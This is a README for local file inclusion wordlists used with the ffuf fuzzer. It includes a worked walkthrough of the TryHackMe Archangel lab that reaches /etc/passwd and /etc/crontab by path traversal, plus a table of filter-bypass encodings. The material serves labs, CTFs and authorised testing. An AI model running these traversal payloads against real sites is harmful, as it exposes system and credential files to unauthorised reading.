# LFI wordlists

Wordlists for testing Local File Inclusion (LFI) with ffuf.
For labs, CTFs and authorised penetration tests only.

| File | Lines | Use |
|---|---|---|
| `lfi-linux-full.txt` | 3,589 | Step 1 on Linux: find a payload that gets past the filter |
| `lfi-windows.txt` | 3,892 | Step 1 on Windows |
| `lfi-files-full.txt` | 413 | Step 2 on Linux: find readable files once a payload works |

## Step 1: find a way in

```bash
ffuf -u 'http://<host>/<page>?<param>=FUZZ' -w lfi-linux-full.txt -c -mr 'root:x:|cm9vdDp4'
ffuf -u 'http://<host>/<page>?<param>=FUZZ' -w lfi-windows.txt -c -mr '\[fonts\]'
```

No hits? Put the folder from the site's normal link in front of `FUZZ`:

```bash
ffuf -u 'http://<host>/<page>?<param>=<folder>/FUZZ' -w lfi-linux-full.txt -c -mr 'root:x:|cm9vdDp4'
```

## Step 2: find readable files

Take the shortest hit, remove `etc/passwd`, and put `FUZZ` in its place:

```bash
ffuf -u 'http://<host>/<page>?<param>=<bypass>FUZZ' -w lfi-files-full.txt -c -ac
```

## Worked example: Archangel (TryHackMe)

The site's normal link names a file, so it is worth testing for LFI:

```
http://mafialive.thm/test.php?view=/var/www/html/development_testing/mrrobot.php
```

| Part | Meaning |
|---|---|
| `test.php` | The page |
| `view` | The parameter that loads a file |
| `/var/www/html/development_testing/` | The folder this site insists on, so it stays in front of `FUZZ` |

**Step 1: find a way in**

```bash
ffuf -u 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/FUZZ' -w lfi-linux-full.txt -c -mr 'root:x:|cm9vdDp4'
```

Shortest hit:

```
..//..//..//..//etc/passwd
```

**Step 2: find readable files**

Remove `etc/passwd` from the hit and put `FUZZ` there:

```bash
ffuf -u 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//FUZZ' -w lfi-files-full.txt -c -ac
```

This showed files such as `etc/crontab` and `var/log/apache2/access.log`.

**Read one of them**

```bash
curl -s 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//etc/crontab'
```

## How the payload works

### Why four `..`?

Each `..` goes up one folder. The site starts four folders deep, so it takes four to reach the top (`/`):

| Payload so far | You are in |
|---|---|
| (start) | `/var/www/html/development_testing` |
| `..//` | `/var/www/html` |
| `..//..//` | `/var/www` |
| `..//..//..//` | `/var` |
| `..//..//..//..//` | `/` |

From `/`, you can go down into any file, such as `etc/passwd`.

- **Count the folders** in the path: that is the minimum number of `..` you need.
- **Too many is fine.** Linux stays at `/`. Too few does not work.
- **Path not shown?** Use 8 or more, or let step 1 find it.

### Why `..//` and not `../`?

This site blocks the text `../..`. The extra slash breaks that text up, and Linux treats `//` the same as `/`.
Other sites have other filters, or none, so always copy the payload that step 1 finds.

| Style | Gets past a filter that... |
|---|---|
| `../` | Isn't there |
| `..//` | Blocks the text `../..` |
| `....//` | Deletes `../` once |
| `..%2f` | Looks for a plain `../` before decoding |
| `%252e%252e%252f` | Decodes once, checks, then decodes again |
| `%00` at the end | Adds an extension such as `.php` (PHP before 5.3.4) |

### ffuf options

| Option | Meaning |
|---|---|
| `-u` | The address to test |
| `FUZZ` | Replaced by each line of the wordlist |
| `-w` | The wordlist |
| `-c` | Coloured output |
| `-mr 'root:x:'` | Show only pages containing this text, which is in every Linux `/etc/passwd` |
| `cm9vdDp4` | `root:x` in Base64, for the `php://filter` payloads |
| `-ac` | Work out what a "not found" page looks like and hide it |
| `-fs <size>` | Hide pages of this size, if `-ac` hides too much or too little |

## Credits

`lfi-linux-full.txt` and `lfi-files-full.txt` include entries from `LFI-Jhaddix.txt` in
[SecLists](https://github.com/danielmiessler/SecLists), used under the MIT License.
See `LICENSE-SecLists`.
